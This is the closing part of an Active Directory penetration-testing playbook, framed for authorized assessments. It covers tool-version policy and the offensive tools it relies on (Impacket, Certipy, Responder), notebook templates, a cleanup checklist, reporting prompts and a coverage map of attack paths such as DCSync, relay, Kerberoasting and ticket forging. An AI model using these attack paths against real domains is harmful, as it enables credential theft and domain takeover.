| UAC/AppLocker/WDAC boundary question              | [AD-HOST-03](active-directory-penetration-testing-playbook.md#ad-host-03)                                                |
| Readable host configuration secret                | [AD-CRED-03](active-directory-penetration-testing-playbook.md#ad-cred-03)                                                |
| SeImpersonate                                     | [AD-HOST-02](active-directory-penetration-testing-playbook.md#ad-host-02)                                                |
| Replication rights                                | [AD-DOM-01](active-directory-penetration-testing-playbook.md#ad-dom-01)                                                  |
| krbtgt material                                   | [AD-PERSIST-01](active-directory-penetration-testing-playbook.md#ad-persist-01) / 27.1; normally stop and report         |
| Domain DPAPI backup key                           | [AD-DPAPI-02](active-directory-penetration-testing-playbook.md#ad-dpapi-02); normally stop broad collection              |
| CA signing private key                            | [AD-PERSIST-02](active-directory-penetration-testing-playbook.md#ad-persist-02) / 27.1; Golden Certificate capability    |
| Service/computer long-term key for a specific SPN | 27.1; Silver Ticket capability if other prerequisites match                                                              |
| Adjacent management/application service           | [AD-SVC-01](active-directory-penetration-testing-playbook.md#ad-svc-01) then route to the product-specific in-scope test |
| Nothing found in a branch                         | Mark negative evidence and proceed to the next independent branch                                                        |

### 34. Tool syntax and source-of-truth policy <a href="#id-34-tool-syntax-and-source-of-truth-policy" id="id-34-tool-syntax-and-source-of-truth-policy"></a>

Offensive tooling evolves faster than a static field guide. A command can remain conceptually correct while its executable name, option spelling, default behavior or safety characteristics change. When the installed tool disagrees with this playbook, apply this order:

* Installed `<tool> --help` / module `--options` output.
* Official documentation for the installed release/tag.
* Official upstream repository examples/source.
* Microsoft/RFC/protocol documentation for semantics.
* This playbook.
* Historical third-party examples.

Never change a target configuration merely to make an old command or attack path work. Record the installed tool version alongside evidence so the exact action remains reproducible during retest.

| Tool                     | Documentation baseline                                                              | Canonical project                                                                                              |
| ------------------------ | ----------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------- |
| Impacket                 | 0.13.1 stable source baseline                                                       | [https://github.com/fortra/impacket](https://github.com/fortra/impacket)                                       |
| NetExec                  | 1.5.1 source baseline                                                               | [https://github.com/Pennyw0rth/NetExec](https://github.com/Pennyw0rth/NetExec)                                 |
| Certipy                  | 5.1.0; wiki includes ESC1–ESC17                                                     | [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)                                             |
| SharpHound/BloodHound    | Use the collector/docs compatible with the deployed BloodHound CE version           | [https://bloodhound.specterops.io](https://bloodhound.specterops.io/)                                          |
| Kerbrute                 | Verify current `userenum` / `passwordspray` options locally                         | [https://github.com/ropnop/kerbrute](https://github.com/ropnop/kerbrute)                                       |
| Responder                | Use active upstream; basic poisoning and analyze mode differ from WPAD/DHCP modes   | [https://github.com/lgandx/Responder](https://github.com/lgandx/Responder)                                     |
| Timeroast                | Current upstream documents MS-SNTP output and Hashcat mode 31300                    | [https://github.com/bvcyber/Timeroast](https://github.com/bvcyber/Timeroast)                                   |
| dploot                   | Upstream README documents 4.0.0 syntax; pin the installed build and subcommand help | [https://github.com/zblurx/dploot](https://github.com/zblurx/dploot)                                           |
| krbrelayx                | Verify target protocol/hostname and installed options before a relay test           | [https://github.com/dirkjanm/krbrelayx](https://github.com/dirkjanm/krbrelayx)                                 |
| SCCMHunter               | Verify the current script/entry point and mode help                                 | [https://github.com/garrettfoster13/sccmhunter](https://github.com/garrettfoster13/sccmhunter)                 |
| Misconfiguration Manager | SCCM attack/defense matrix is living guidance; use current technique IDs            | [https://github.com/subat0mik/Misconfiguration-Manager](https://github.com/subat0mik/Misconfiguration-Manager) |

## Appendix A — Field notebook templates <a href="#appendix-a-field-notebook-templates" id="appendix-a-field-notebook-templates"></a>

### A.1 Identity inventory <a href="#a-1-identity-inventory" id="a-1-identity-inventory"></a>

| Identity | Domain | Type | Source | Credential refs | Groups/roles | SPNs | Owned? | Notes |
| -------- | ------ | ---- | ------ | --------------- | ------------ | ---- | ------ | ----- |
|          |        |      |        |                 |              |      |        |       |

### A.2 Credential inventory <a href="#a-2-credential-inventory" id="a-2-credential-inventory"></a>

| ID       | Principal | Type                            | Source | Scope/target | Validated protocol | First seen | Storage ref | Notes |
| -------- | --------- | ------------------------------- | ------ | ------------ | ------------------ | ---------- | ----------- | ----- |
| CRED-001 |           | password/hash/AES/TGT/PFX/DPAPI |        |              |                    |            |             |       |

### A.3 Host inventory <a href="#a-3-host-inventory" id="a-3-host-inventory"></a>

| Host | IP | Role | OS/build | SMB signing | WinRM | RDP | MSSQL | Local admin refs | Privileged session notes |
| ---- | -- | ---- | -------- | ----------- | ----- | --- | ----- | ---------------- | ------------------------ |
|      |    |      |          |             |       |     |       |                  |                          |

### A.4 Primitive inventory <a href="#a-4-primitive-inventory" id="a-4-primitive-inventory"></a>

| ID       | Owned principal | Primitive                 | Target | Validation | Expected result | Status | Rollback |
| -------- | --------------- | ------------------------- | ------ | ---------- | --------------- | ------ | -------- |
| PRIM-001 |                 | WriteDACL/RBCD/relay/etc. |        |            |                 |        |          |

### A.5 Command/evidence log <a href="#a-5-command-evidence-log" id="a-5-command-evidence-log"></a>

| Time | Operator | Source | Target | Tool/version | Command ref | Result type | Evidence file | Next branch |
| ---- | -------- | ------ | ------ | ------------ | ----------- | ----------- | ------------- | ----------- |
|      |          |        |        |              |             |             |               |             |

### A.6 Findings register <a href="#a-6-findings-register" id="a-6-findings-register"></a>

| ID    | Title | Severity | Root cause | Affected | Attack path | Evidence | Recommendation | Retest |
| ----- | ----- | -------- | ---------- | -------- | ----------- | -------- | -------------- | ------ |
| AD-01 |       |          |            |          |             |          |                |        |

## Appendix B — Cleanup checklist <a href="#appendix-b-cleanup-checklist" id="appendix-b-cleanup-checklist"></a>

* Remove operator-created machine/user accounts.
* Restore group membership changes.
* Restore DACL/owner changes and verify inheritance.
* Remove/restore `msDS-AllowedToActOnBehalfOfOtherIdentity` RBCD changes.
* Remove shadow KeyCredentials and verify original `msDS-KeyCredentialLink` state.
* Restore any GPO changes and force no additional policy refresh unless agreed.
* Revoke/delete test certificates where appropriate; preserve evidence first.
* Remove files placed on SMB shares/endpoints.
* Remove services/tasks created by remote execution tooling when not automatically cleaned.
* Stop poisoning/relay listeners and delete local capture copies according to evidence policy.
* Delete temporary DNS records created for testing.
* Clear test SQL configuration changes such as `xp_cmdshell` if altered.
* Remove SCCM/PXE test artifacts.
* Confirm no persistence mechanism or forged credential was left in production.
* Re-run targeted checks to prove cleanup, and retain cleanup evidence.

## Appendix C — Reporting language prompts <a href="#appendix-c-reporting-language-prompts" id="appendix-c-reporting-language-prompts"></a>

Use these questions while converting technical notes to findings:

* What exact trust boundary was crossed?
* What did the attacker need before this weakness became usable?
* Which configuration or permission is the root cause?
* Is the observed object/setting inherently unsafe, or only dangerous in combination?
* What was the minimum proof that demonstrated impact?
* Which evidence proves the path without relying on a scanner label?
* Can remediation break the path at more than one point?
* What exact observable condition should be tested during retest?
* Did the exploitation create any temporary object that must be cleaned?
* Did the test expose credentials that should be rotated even after cleanup?

## Appendix D — Mind-map coverage and deliberate boundaries <a href="#appendix-d-mind-map-coverage-and-deliberate-boundaries" id="appendix-d-mind-map-coverage-and-deliberate-boundaries"></a>

The source is the [Orange Cyberdefense ocd-mindmaps project](https://github.com/Orange-Cyberdefense/ocd-mindmaps), specifically [AD v2025.03](https://orange-cyberdefense.github.io/ocd-mindmaps/img/mindmap_ad_dark_classic_2025.03.excalidraw.svg), credited there to Mayfly and contributors. This playbook reorganizes the branches and replaces historical command assumptions with explicit prerequisites and evidence. It is not a verbatim command transcription or a guarantee of complete AD attack coverage.

`Procedure` means this playbook provides concrete steps/commands for the stated objective. `Assessment` means prerequisite/configuration/impact validation, not every exploit implementation. `External` means a separate specialist workflow is required and must remain untested in the coverage record unless actually performed.

| Mind-map branch                                              | Primary home                                                                                                                                                   | Depth / boundary                                                                                                       |
| ------------------------------------------------------------ | -------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------- |
| Network, DNS, DC identification                              | Chapters 2–3                                                                                                                                                   | Procedure; TCP and selected UDP inventory.                                                                             |
| Anonymous SMB/LDAP, usernames                                | Chapters 4–6                                                                                                                                                   | Procedure; alternative RID/SAMR tools are not repeated.                                                                |
| AS-REP and password policy/spray                             | [AD-KRB-02](active-directory-penetration-testing-playbook.md#ad-krb-02), [AD-PASS-01](active-directory-penetration-testing-playbook.md#ad-pass-01)/02          | Procedure; resultant policy and attempt budget required.                                                               |
| Kerberoasting without preauthentication                      | [AD-KRB-05](active-directory-penetration-testing-playbook.md#ad-krb-05)                                                                                        | Procedure; distinct prerequisite account.                                                                              |
| Timeroasting                                                 | [AD-KRB-03](active-directory-penetration-testing-playbook.md#ad-krb-03)                                                                                        | Procedure; MS-SNTP collection and format.                                                                              |
| AS-REQ capture                                               | [AD-KRB-06](active-directory-penetration-testing-playbook.md#ad-krb-06)                                                                                        | Assessment/inspection; exact-format extraction and cracking converter external.                                        |
| LLMNR/NBT-NS/mDNS capture                                    | [AD-NTLM-01](active-directory-penetration-testing-playbook.md#ad-ntlm-01)/02                                                                                   | Procedure; passive observation and active capture distinguished.                                                       |
| ARP/DHCPv6 MITM                                              | [AD-NTLM-01](active-directory-penetration-testing-playbook.md#ad-ntlm-01), chapter 8                                                                           | Assessment; active network-redirection implementation external.                                                        |
| RPC coercion, WebClient                                      | [AD-NTLM-03](active-directory-penetration-testing-playbook.md#ad-ntlm-03), [AD-KRB-RELAY-01](active-directory-penetration-testing-playbook.md#ad-krb-relay-01) | Discovery and compatibility assessment; file-drop/trigger variants are not automatically executed.                     |
| NTLM/Kerberos relay                                          | Chapter 8                                                                                                                                                      | Destination/source assessment plus selected listener procedures; no universal cross-protocol exploit recipe.           |
| WSUS                                                         | [AD-WSUS-01](active-directory-penetration-testing-playbook.md#ad-wsus-01)                                                                                      | Policy/transport/control assessment; update publication/execution external.                                            |
| BloodHound and manual directory inventory                    | Chapters 5, 10                                                                                                                                                 | Procedure; DC-only and host-derived data distinguished.                                                                |
| Shares, SYSVOL, GPP                                          | Chapter 11                                                                                                                                                     | Procedure; bounded inventory and legacy-secret validation.                                                             |
| ACL, groups, shadow credentials, RBCD                        | Chapter 12                                                                                                                                                     | Selected procedures plus exact-right validation. Ownership/DACL changes require target-specific rollback.              |
| GPO and DNS administration                                   | Chapter 13                                                                                                                                                     | Assessment; mass policy deployment and plugin-DLL execution intentionally not default proofs.                          |
| Delegation                                                   | Chapter 14, [AD-ACL-04](active-directory-penetration-testing-playbook.md#ad-acl-04)                                                                            | Inventory and selected ticket procedures; source identity protections still apply.                                     |
| AD CS                                                        | Chapter 15, [AD-CERT-01](active-directory-penetration-testing-playbook.md#ad-cert-01)/02                                                                       | Enumeration, ESC1 and HTTP-relay procedures; ESC2–ESC17 have triage criteria, not individual exploit tutorials.        |
| SCCM/PXE/NAA                                                 | Chapter 16                                                                                                                                                     | Discovery/PXE procedures and management-plane taxonomy; individual takeover/execution workflows external.              |
| MSSQL and linked servers                                     | Chapter 17                                                                                                                                                     | Login, relationship and read-only linked-query procedures; OS execution not enabled by default.                        |
| LAPS/gMSA/dMSA                                               | Chapter 18                                                                                                                                                     | Credential-read and posture procedures; historical dMSA exploitation depends on patch state.                           |
| Entra Connect                                                | [AD-CONNECT-01](active-directory-penetration-testing-playbook.md#ad-connect-01)                                                                                | Asset/trust assessment; cloud tenant testing and product-specific extraction external.                                 |
| Trusts and forest boundaries                                 | Chapter 19                                                                                                                                                     | Inventory and authorization assessment; ticket-forging variants evaluated as prerequisites unless separately required. |
| Credential reuse and ticket conversion                       | [AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01), chapters 20, 24                                                                     | Procedure; canonical commands are not duplicated per branch.                                                           |
| Local privilege, application control                         | Chapter 21                                                                                                                                                     | Inventory and prerequisite assessment; build-specific exploit/bypass external.                                         |
| SAM/LSA, host files, certificates                            | Chapter 22, [AD-CERT-02](active-directory-penetration-testing-playbook.md#ad-cert-02)                                                                          | Selected collection/inventory procedures.                                                                              |
| LSASS, token/session impersonation, KeePass injection        | [AD-CRED-02](active-directory-penetration-testing-playbook.md#ad-cred-02), chapters 21–22                                                                      | Protection/impact assessment; invasive implementation external.                                                        |
| DPAPI and backup keys                                        | Chapter 23                                                                                                                                                     | Selected offline decryption and backup-key acquisition procedures; all-user application triage not implied.            |
| Remote execution                                             | Chapter 25                                                                                                                                                     | Method-selection assessment; authentication success alone is not proof of execution.                                   |
| DCSync / NTDS                                                | Chapter 26                                                                                                                                                     | Targeted and full-domain replication procedures; offline VSS/IFM extraction external.                                  |
| Golden/Silver/Diamond/Sapphire, CA keys, DCShadow, DSRM, SSP | Chapter 27                                                                                                                                                     | Prerequisite/impact assessment; live persistence deployment not the default.                                           |
| Historic CVEs and adjacent applications                      | Chapters 2, 28                                                                                                                                                 | Product/build/configuration gates; product-specific exploit procedures external.                                       |
| Offline cracking                                             | Chapter 29                                                                                                                                                     | Common format procedures; tool-specific formats require their producer’s conversion guidance.                          |

## Appendix E — Technical references and maintenance <a href="#appendix-e-technical-references-and-maintenance" id="appendix-e-technical-references-and-maintenance"></a>

Use the original source for a specific mechanism, not the mind map as proof that a command is current. References below complement each card’s tool links.

| Subject                           | Primary reference                                                                                                                                                                      |
| --------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Assessment process                | [NIST SP 800-115](https://csrc.nist.gov/pubs/sp/800/115/final)                                                                                                                         |
| Forest security boundary          | [Microsoft AD DS terms](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/appendix-a--reviewing-key-ad-ds-terms)                                                    |
| LDAP transport/authentication     | [OpenLDAP security](https://www.openldap.org/doc/admin26/security.html)                                                                                                                |
| SMB client authentication options | [Samba smbclient](https://www.samba.org/samba/docs/current/man-html/smbclient.1.html)                                                                                                  |
| Password policy resolution        | [Get-ADUserResultantPasswordPolicy](https://learn.microsoft.com/en-us/powershell/module/activedirectory/get-aduserresultantpasswordpolicy)                                             |
| Certificate mapping enforcement   | [Microsoft KB5014754](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16) |
| Credential Guard state            | [Microsoft Credential Guard configuration](https://learn.microsoft.com/en-us/windows/security/identity-protection/credential-guard/configure)                                          |
| Local privilege assessment        | [PrivescCheck](https://github.com/itm4n/PrivescCheck)                                                                                                                                  |
| dMSA design                       | [Microsoft dMSA overview](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/delegated-managed-service-accounts/delegated-managed-service-accounts-overview)       |
| BadSuccessor patch tracking       | [Microsoft CVE-2025-53779](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-53779)                                                                                       |
| Hash formats                      | [Hashcat example hashes](https://hashcat.net/wiki/doku.php?id=example_hashes)                                                                                                          |

Before publishing a new revision, record tool tags/commits and Windows/CA/DC builds used in verification, recheck version-sensitive options, verify the document’s internal links and repeat only the lab procedures affected by the change. Keep three claims separate: source-reviewed syntax, a procedure executed in a named lab, and an observed client-environment result. This playbook is practical guidance aligned with an assessment lifecycle, not a certification of compliance with a standard.
